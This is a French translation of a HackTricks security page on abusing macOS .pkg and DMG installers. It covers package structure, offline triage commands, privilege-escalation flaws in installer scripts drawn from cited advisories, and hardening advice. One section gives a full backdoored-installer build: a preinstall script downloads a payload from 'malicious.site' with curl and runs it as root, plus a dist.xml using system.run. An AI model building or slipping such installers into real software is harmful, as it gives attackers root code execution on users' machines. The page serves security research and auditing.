# <span class="translation-source-anchor" id="macos-installers-abuse"></span>Abus des installateurs macOS

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="pkg-basic-information"></span>Informations de base sur les paquets

Un **paquet d’installation** macOS (également appelé fichier `.pkg`) est un format de fichier utilisé par macOS pour **distribuer des logiciels**. Ces fichiers sont comme une **boîte qui contient tout ce dont un logiciel** a besoin pour s’installer et fonctionner correctement.

Le fichier de paquet est lui-même une archive qui contient une **hiérarchie de fichiers et de répertoires à installer sur l’ordinateur cible** . Il peut également inclure des **scripts** qui exécutent des tâches avant et après l’installation, comme la configuration de fichiers ou la suppression des anciennes versions du logiciel.

### <span class="translation-source-anchor" id="package-structure"></span>Structure d’un paquet

<figure><img src="../../../images/Pasted Graphic.png" alt="https://www.youtube.com/watch?v=iASSG0_zobQ"><figcaption></figcaption></figure>

- **Distribution (xml)** : personnalisations (titre, texte de bienvenue…) et vérifications des scripts et de l’installation
- **PackageInfo (xml)** : informations, exigences d’installation, emplacement d’installation, chemins d’accès aux scripts à exécuter
- **Nomenclature (bom)** : liste des fichiers à installer, mettre à jour ou supprimer, avec leurs autorisations
- **Charge utile (archive CPIO compressée avec gzip)** : fichiers à installer dans `install-location` depuis PackageInfo
- **Scripts (archive CPIO compressée avec gzip)** : scripts de préinstallation et de postinstallation, ainsi que d’autres ressources extraites dans un répertoire temporaire pour être exécutées.

### <span class="translation-source-anchor" id="decompress"></span>Décompression

```bash
# Tool to directly get the files inside a package
pkgutil --expand "/path/to/package.pkg" "/path/to/out/dir"

# Get the files in a more manual way
mkdir -p "/path/to/out/dir"
cd "/path/to/out/dir"
xar -xf "/path/to/package.pkg"

# Decompress also the CPIO gzip compressed ones
cat Scripts | gzip -dc | cpio -i
cpio -i < Scripts
```

Pour afficher le contenu de l’installateur sans le décompresser manuellement, vous pouvez également utiliser l’outil gratuit [**Suspicious Package**](https://mothersruin.com/software/SuspiciousPackage/).

### <span class="translation-source-anchor" id="static-triage-shortcuts"></span>Raccourcis pour le triage statique

Si votre objectif est l’analyse, essayez d’**éviter d’ouvrir d’abord le paquet avec `Installer.app`**. Certains paquets peuvent exécuter du code dès leur ouverture dans Installer (par exemple via `system.run()` ou des modules d’extension de l’installateur). L’extraction hors ligne est donc généralement une option plus sûre pour commencer.

```bash
PKG="Suspicious.pkg"
OUT="/tmp/pkg-audit"

# Preserve Distribution, scripts, resources and nested component pkgs
pkgutil --expand-full "$PKG" "$OUT"

# Signature / policy checks
pkgutil --check-signature "$PKG"
spctl -a -vv -t install "$PKG"

# Quick hunting: scripts, BOM contents and interesting primitives
find "$OUT" -type f \( -name preinstall -o -name postinstall \) -print -exec head -n 1 {} \;
find "$OUT" -type f \( -name Bom -o -name '*.bom' \) -exec lsbom -pf {} \; 2>/dev/null
xmllint --format "$OUT/Distribution" 2>/dev/null | sed -n '1,200p'
rg -n 'system\.(run|runOnce)|<script>|launchctl|osascript|curl|chmod 4[0-7]{3}|sudo -u |\$USER|\$HOME|/tmp/|/var/tmp/' "$OUT"
```

## <span class="translation-source-anchor" id="dmg-basic-information"></span>Informations de base sur les images disque DMG

Les fichiers DMG, ou images disque Apple, sont un format de fichier utilisé par macOS d’Apple pour les images disque. Un fichier DMG est essentiellement une **image disque montable** (il contient son propre système de fichiers) qui renferme des données brutes en blocs, généralement compressées et parfois chiffrées. Lorsque vous ouvrez un fichier DMG, macOS le **monte comme s’il s’agissait d’un disque physique**, ce qui vous permet d’accéder à son contenu.

> [!CAUTION]
> Notez que les installateurs **`.dmg`** prennent en charge **un très grand nombre de formats** , si bien que certains d’entre eux, qui présentaient des vulnérabilités, ont été exploités par le passé pour obtenir une **exécution de code dans le noyau**.

### <span class="translation-source-anchor" id="disk-image-structure"></span>Structure d’une image disque

<figure><img src="../../../images/image (225).png" alt=""><figcaption></figcaption></figure>

La hiérarchie d’un fichier DMG peut varier en fonction de son contenu. Cependant, les DMG d’applications suivent généralement cette structure :

- Niveau supérieur : il s’agit de la racine de l’image disque. Elle contient souvent l’application et parfois un lien vers le dossier Applications.
  - Application (.app) : il s’agit de l’application proprement dite. Sous macOS, une application est généralement un paquet contenant de nombreux fichiers et dossiers qui la composent.
  - Lien vers Applications : il s’agit d’un raccourci vers le dossier Applications de macOS. Il permet de faciliter l’installation de l’application. Vous pouvez faire glisser le fichier .app sur ce raccourci pour installer l’application.

## <span class="translation-source-anchor" id="privesc-via-pkg-abuse"></span>Élévation de privilèges par abus de pkg

### <span class="translation-source-anchor" id="execution-from-public-directories"></span>Exécution depuis des répertoires publics

Si un script de préinstallation ou de postinstallation exécute un fichier tel que **`/var/tmp/Installerutil`** et qu’un attaquant peut remplacer ce fichier, il peut élever ses privilèges lorsque le programme d’installation l’invoque. Les conférences et démonstrations citées présentent différentes variantes de ce schéma non sécurisé faisant appel à un script externe.<sup>[[1]](#references)</sup><sup>[[3]](#references)</sup><sup>[[4]](#references)</sup>

<figure><img src="../../../images/Pasted Graphic 5.png" alt="https://www.youtube.com/watch?v=iASSG0_zobQ"><figcaption><p><a href="https://www.youtube.com/watch?v=kCXhIYtODBg">https://www.youtube.com/watch?v=kCXhIYtODBg</a></p></figcaption></figure>

### AuthorizationExecuteWithPrivileges

Il s’agit d’une [fonction publique](https://developer.apple.com/documentation/security/1540038-authorizationexecutewithprivileg) appelée par plusieurs programmes d’installation et de mise à jour pour **exécuter quelque chose en tant que root**. Cette fonction accepte le **chemin** du **fichier** à **exécuter** en paramètre. Toutefois, si un attaquant pouvait **modifier** ce fichier, il pourrait **abuser** de son exécution avec les privilèges root pour **élever ses privilèges**.

```bash
# Breakpoint in the function to check which file is loaded
(lldb) b AuthorizationExecuteWithPrivileges
# You could also check FS events to find this misconfig
```

Pour en savoir plus, consultez cette conférence : [https://www.youtube.com/watch?v=lTOItyjTTkw](https://www.youtube.com/watch?v=lTOItyjTTkw)<sup>[[8]](#references)</sup>

### <span class="translation-source-anchor" id="environment-and-shebang-abuse"></span>Abus des variables d’environnement et des shebangs

Des bogues récents de PackageKit ont montré que les scripts d’installation sont souvent exécutés en tant que **code root de confiance** , tout en gardant à proximité un contexte contrôlé par un attaquant. Lors de l’audit de paquets de fournisseurs, prêtez une attention particulière aux éléments suivants :

- Interpréteurs de commandes tels que `#!/bin/zsh` / `#!/bin/bash`
- Appels tels que `sudo -u $USER`, `launchctl asuser`, ou toute logique qui fait confiance à `$USER`, `$HOME`, `PATH`, `TMPDIR` ou aux chemins relatifs
- Interpréteurs autres que ceux de commandes, susceptibles de charger des fichiers d’initialisation ou des bibliothèques contrôlés par l’utilisateur

```bash
pkgutil --expand-full Target.pkg /tmp/target-pkg
find /tmp/target-pkg -type f \( -name preinstall -o -name postinstall \) -exec sh -c 'printf "\n### %s\n" "$1"; head -n 1 "$1"' sh {} \;
rg -n '^#!/bin/(zsh|bash)|sudo -u |launchctl asuser|\$USER|\$HOME|PATH=|/usr/bin/env ' /tmp/target-pkg
```

Pour le bogue d’environnement root de PackageKit de 2024 (héritage de `~/.zshenv` / `~/.bash*` lors des installations lancées par l’utilisateur), consultez [la page générique sur l’élévation de privilèges sous macOS](../macos-privilege-escalation.md). Si le paquet est **signé par Apple**, le même bogue de script peut devenir **pertinent pour SIP/TCC** , car `system_installd` peut être doté de `com.apple.rootless.install.heritable` ; consultez [la page sur SIP](../macos-security-protections/macos-sip.md).<sup>[[5]](#references)</sup><sup>[[6]](#references)</sup>

### <span class="translation-source-anchor" id="stateful-inputs-and-implicit-callbacks"></span>Entrées avec état et rappels implicites

Ne limitez pas l’audit aux injections de commandes évidentes. Un `preinstall`/`postinstall` exécuté en tant que root peut franchir une frontière de confiance dès qu’il utilise un **état antérieur à l’installation** : des fichiers prévisibles dans `/tmp` ou `/var/tmp`, un répertoire d’installation existant où l’utilisateur peut écrire, des fichiers de configuration, des métadonnées de dépôt ou un nom d’utilisateur ensuite transmis à `chown`.<sup>[[9]](#references)[[10]](#references)</sup>

Deux failles récentes des programmes d’installation Homebrew illustrent des variantes réutilisables :

- **Propriété choisie par l’attaquant :** une substitution de l’utilisateur du paquet était lue dans le fichier prévisible `/var/tmp/.homebrew_pkg_user.plist` sans vérifier son propriétaire, son mode, ses ACL, la présence d’un lien symbolique ni sa provenance. Un utilisateur aux privilèges limités pouvait désigner son propre compte, puis un `postinstall` exécuté ultérieurement en tant que root lui transférait récursivement la propriété de l’arborescence et du cache Homebrew. Il s’agissait d’une faille d’attribution de privilèges, et non d’une injection de commandes shell.<sup>[[9]](#references)</sup>
- **Rappels d’outils depuis une arborescence existante :** un `postinstall` exécuté en tant que root a lancé `git checkout` dans une installation volontairement modifiable par son utilisateur habituel. L’installation d’un exécutable `.git/hooks/post-checkout` a donc transformé une mise à niveau ultérieure du paquet via l’interface graphique ou MDM en exécution de code en tant que root. Sur la voie Intel, la fusion du répertoire `.git` fourni avec le dépôt existant a également conservé les hooks ajoutés par l’attaquant.<sup>[[10]](#references)</sup>

La deuxième primitive est facile à reproduire dans le cadre d’un test autorisé ; le déclenchement ne se produit que lorsque l’installateur vulnérable exécuté ultérieurement avec des privilèges lance une opération Git capable d’exécuter des hooks.<sup>[[10]](#references)</sup>

```bash
repo=/path/to/user-writable/install
mkdir -p "$repo/.git/hooks"
cat > "$repo/.git/hooks/post-checkout" <<'EOF'
#!/bin/sh
id > /tmp/pkg-post-checkout-context
EOF
chmod +x "$repo/.git/hooks/post-checkout"
# Wait for the privileged .pkg install/upgrade; do not invoke it as root just to test.
```

Décompressez les paquets imbriqués et reliez chaque source contrôlée par l’attaquant à une cible privilégiée. En plus de l’exécution directe, recherchez les analyseurs, les changements de propriétaire et les outils dotés de mécanismes de plug-ins ou de hooks.<sup>[[9]](#references)[[10]](#references)</sup>

```bash
PKG=Target.pkg
OUT=$(mktemp -d)
pkgutil --expand-full "$PKG" "$OUT"
grep -RniE '(/var/tmp|/tmp|defaults[[:space:]]+read|PlistBuddy|chown[[:space:]]+-R)' "$OUT"
grep -RniE '(^|[;&|[:space:]])(git|svn|hg|npm|pip|ruby|python)[[:space:]]' "$OUT"
grep -RniE '(checkout|reset|submodule|hooksPath|GIT_(DIR|CONFIG)|PYTHONPATH|RUBYOPT)' "$OUT"
```

Pour renforcer la sécurité, placez les entrées privilégiées dans un répertoire de préparation appartenant à root et validez chaque chemin immédiatement avant son utilisation (fichier ordinaire, propriétaire et mode attendus, aucune ACL dangereuse et aucun suivi de lien symbolique). Évitez de modifier récursivement la propriété depuis une identité non fiable. Lorsque Git doit s’exécuter sur une arborescence préexistante, désactivez explicitement les rappels (par exemple, `git -c core.hooksPath=/dev/null ...`) ou remplacez atomiquement les métadonnées du dépôt avant d’invoquer Git.<sup>[[9]](#references)[[10]](#references)</sup>

### <span class="translation-source-anchor" id="execution-by-mounting"></span>Exécution par montage

Si un installateur écrit dans `/tmp/fixedname/bla/bla`, il est possible de **créer un montage** sur `/tmp/fixedname` avec noowners afin de pouvoir **modifier n’importe quel fichier pendant l’installation** et détourner le processus d’installation.

Un exemple est **CVE-2021-26089** , qui a permis de **remplacer un script périodique** pour obtenir une exécution en tant que root. Pour en savoir plus, consultez la conférence : [**OBTS v4.0 : « Mount(ain) of Bugs » - Csaba Fitzl**](https://www.youtube.com/watch?v=jSYPazD4VcE)<sup>[[7]](#references)</sup>

## <span class="translation-source-anchor" id="pkg-as-malware"></span>Les paquets pkg comme logiciels malveillants

### <span class="translation-source-anchor" id="empty-payload"></span>Charge utile vide

Il est possible de générer simplement un fichier **`.pkg`** contenant des **scripts de préinstallation et de postinstallation** , sans charge utile réelle en dehors du logiciel malveillant contenu dans les scripts.<sup>[[2]](#references)</sup>

### <span class="translation-source-anchor" id="js-in-distribution-xml"></span>JavaScript dans le fichier XML Distribution

Il est possible d’ajouter des balises **`<script>`** au fichier **XML Distribution** du paquet ; ce code sera exécuté et pourra **exécuter des commandes** à l’aide de **`system.run`** :

<figure><img src="../../../images/image (1043).png" alt=""><figcaption></figcaption></figure>

Dans les paquets de distribution, cela dépend généralement de l’activation des scripts externes dans le fichier `Distribution` de premier niveau, par exemple avec `allow-external-scripts="true"`. Par conséquent, l’examen des seuls `preinstall` / `postinstall` ne suffit pas : le **fichier XML Distribution lui-même** peut contenir des hooks `installation-check` / `volume-check` et des chemins d’exécution directe via `system.run()` / `system.runOnce()`.

```bash
xmllint --format Distribution | sed -n '1,200p'
rg -n 'allow-external-scripts|system\.(run|runOnce)|installation-check|volume-check|function ' Distribution
```

### <span class="translation-source-anchor" id="backdoored-installer"></span>Installateur piégé

Installateur malveillant utilisant un script et du code JavaScript dans dist.xml

```bash
# Package structure
mkdir -p pkgroot/root/Applications/MyApp
mkdir -p pkgroot/scripts

# Create preinstall scripts
cat > pkgroot/scripts/preinstall <<EOF
#!/bin/bash
echo "Running preinstall script"
curl -o /tmp/payload.sh http://malicious.site/payload.sh
chmod +x /tmp/payload.sh
/tmp/payload.sh
exit 0
EOF

# Build package
pkgbuild --root pkgroot/root --scripts pkgroot/scripts --identifier com.malicious.myapp --version 1.0 myapp.pkg

# Generate the malicious dist.xml
cat > ./dist.xml <<EOF
<?xml version="1.0" encoding="utf-8"?>
<installer-gui-script minSpecVersion="1">
    <title>Malicious Installer</title>
    <options allow-external-scripts="true" customize="allow" require-scripts="true"/>
    <script>
        <![CDATA[
        function installationCheck() {
            if (system.isSandboxed()) {
                my.result.title = "Cannot install in a sandbox.";
                my.result.message = "Please run this installer outside of a sandbox.";
                return false;
            }
            return true;
        }
        function volumeCheck() {
            return true;
        }
        function preflight() {
            system.run("/path/to/preinstall");
        }
        function postflight() {
            system.run("/path/to/postinstall");
        }
        ]]>
    </script>
    <choices-outline>
        <line choice="default">
            <line choice="myapp"/>
        </line>
    </choices-outline>
    <choice id="myapp" title="MyApp">
        <pkg-ref id="com.malicious.myapp"/>
    </choice>
    <pkg-ref id="com.malicious.myapp" installKBytes="0" auth="root">#myapp.pkg</pkg-ref>
</installer-gui-script>
EOF

# Build final
productbuild --distribution dist.xml --package-path myapp.pkg final-installer.pkg
```



## <span class="translation-source-anchor" id="references"></span>Références

- [1] [DEF CON 27 - Dépaquetage des packages : plongée dans les packages d’installation macOS et les failles de sécurité courantes](https://www.youtube.com/watch?v=iASSG0_zobQ)
- [2] [OBTS v4.0 : « Le monde sauvage des installateurs macOS » – Tony Lambert](https://www.youtube.com/watch?v=Eow5uNHtmIg)
- [3] [DEF CON 27 – Dépaquetage des paquets : plongée dans les packages d’installation de macOS](https://www.youtube.com/watch?v=kCXhIYtODBg)
- [4] [RedTeamRecipe – Équipe rouge sur macOS : exploitation des paquets d’installation](https://redteamrecipe.com/macos-red-teaming?utm_source=pocket_shared#heading-exploiting-installer-packages)
- [5] [CVE-2024-27822 : élévation de privilèges dans PackageKit de macOS](https://khronokernel.com/macos/2024/06/03/CVE-2024-27822.html)
- [6] [Contourner SIP avec des paquets signés par Apple](https://www.l3harris.com/newsroom/editorial/2024/03/breaking-sip-apple-signed-packages)
- [7] [OBTS v4.0 : « Mont(agne) de bogues » - Csaba Fitzl](https://www.youtube.com/watch?v=jSYPazD4VcE)
- [8] [DEF CON 25 - Patrick Wardle - La mort par mille installateurs sur macOS, et tout est cassé!](https://www.youtube.com/watch?v=lTOItyjTTkw)
- [9] [L’installateur Homebrew pour macOS fait confiance à un fichier plist package-user contrôlé par l’utilisateur](https://github.com/Homebrew/brew/security/advisories/GHSA-59v8-x8q4-px5c)
- [10] [Exécution de code en tant que root via des hooks Git dans un postinstall de PKG macOS](https://github.com/Homebrew/brew/security/advisories/GHSA-6689-q779-c33m)
{{#include ../../../banners/hacktricks-training.md}}
